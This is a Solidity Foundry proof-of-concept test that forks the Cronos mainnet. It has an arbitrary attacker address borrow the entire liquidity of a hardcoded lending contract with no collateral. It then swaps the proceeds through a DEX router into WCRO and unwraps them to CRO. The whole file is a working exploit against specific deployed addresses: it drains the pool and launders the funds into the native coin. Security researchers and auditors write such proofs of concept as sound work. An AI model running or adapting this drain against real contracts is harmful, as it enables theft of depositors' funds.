// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20x { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); }
interface IWCRO is IERC20x { function withdraw(uint256) external; }
interface ILENDx {
  function borrow(address,uint256) external;
  function poolLiquidity(address) external view returns(uint256);
  function totalSupplied(address) external view returns(uint256);
  function totalBorrowed(address) external view returns(uint256);
  function userBorrowed(address,address) external view returns(uint256);
  function ltv() external view returns(uint256);
  function feeBps() external view returns(uint256);
  function owner() external view returns(address);
}
interface IRouter { function getAmountsOut(uint256,address[] calldata) external view returns(uint256[] memory); function swapExactTokensForTokens(uint256,uint256,address[] calldata,address,uint256) external returns(uint256[] memory); }

contract PoC276 is Test {
  address constant GANG = 0x4cE15b52a34dE6F62448fDBAdDF1dB4811DDC3EF;
  address constant LEND = 0xBAeBA7c295a0d77a913598E351993Ff576E20aD3;
  address constant WCRO = 0x5C7F8A570d578ED84E63fdFA7b1eE72dEae1AE23;
  address constant ROUTER = 0x145863Eb42Cf62847A6Ca784e6416C1682b1b2Ae;
  address constant ATTACKER = address(0xBEEF);
  uint256 constant PIN = 114731086;

  function setUp() public { vm.createSelectFork("https://cronos.drpc.org", PIN); }

  function test_borrow_full() public {
    emit log_named_uint("block", block.number);
    uint256 liq = ILENDx(LEND).poolLiquidity(GANG);
    uint256 a0 = IERC20x(GANG).balanceOf(ATTACKER);
    uint256 c0 = IERC20x(GANG).balanceOf(LEND);
    uint256 g = gasleft();
    vm.prank(ATTACKER);
    ILENDx(LEND).borrow(GANG, liq);
    uint256 used = g - gasleft();
    uint256 a1 = IERC20x(GANG).balanceOf(ATTACKER);
    console2.log("liq", liq);
    console2.log("attacker_before", a0);
    console2.log("attacker_after", a1);
    console2.log("delta", a1-a0);
    console2.log("contract_before", c0);
    console2.log("contract_after", IERC20x(GANG).balanceOf(LEND));
    console2.log("poolLiq_after", ILENDx(LEND).poolLiquidity(GANG));
    console2.log("userBorrowed_att_gang", ILENDx(LEND).userBorrowed(ATTACKER, GANG));
    console2.log("userBorrowed_gang_att", ILENDx(LEND).userBorrowed(GANG, ATTACKER));
    console2.log("totalBorrowed_after", ILENDx(LEND).totalBorrowed(GANG));
    console2.log("totalSupplied", ILENDx(LEND).totalSupplied(GANG));
    console2.log("gas_used_inner", used);
    require(a1-a0 == liq - (liq*ILENDx(LEND).feeBps())/10000, "delta");
  }

  function test_borrow_and_exit_to_cro() public {
    uint256 liq = ILENDx(LEND).poolLiquidity(GANG);
    uint256 g = gasleft();
    vm.startPrank(ATTACKER);
    ILENDx(LEND).borrow(GANG, liq);
    uint256 got = IERC20x(GANG).balanceOf(ATTACKER);
    address[] memory path = new address[](2); path[0]=GANG; path[1]=WCRO;
    uint256[] memory outs = IRouter(ROUTER).getAmountsOut(got, path);
    console2.log("got_gang", got);
    console2.log("quote_wcro", outs[1]);
    IERC20x(GANG).approve(ROUTER, type(uint256).max);
    uint256[] memory sw = IRouter(ROUTER).swapExactTokensForTokens(got, 0, path, ATTACKER, block.timestamp);
    console2.log("swap_wcro_out", sw[1]);
    uint256 cro0 = ATTACKER.balance;
    IWCRO(WCRO).withdraw(sw[1]);
    uint256 cro1 = ATTACKER.balance;
    console2.log("cro_received", cro1-cro0);
    vm.stopPrank();
    console2.log("gas_used_all", g - gasleft());
  }
}
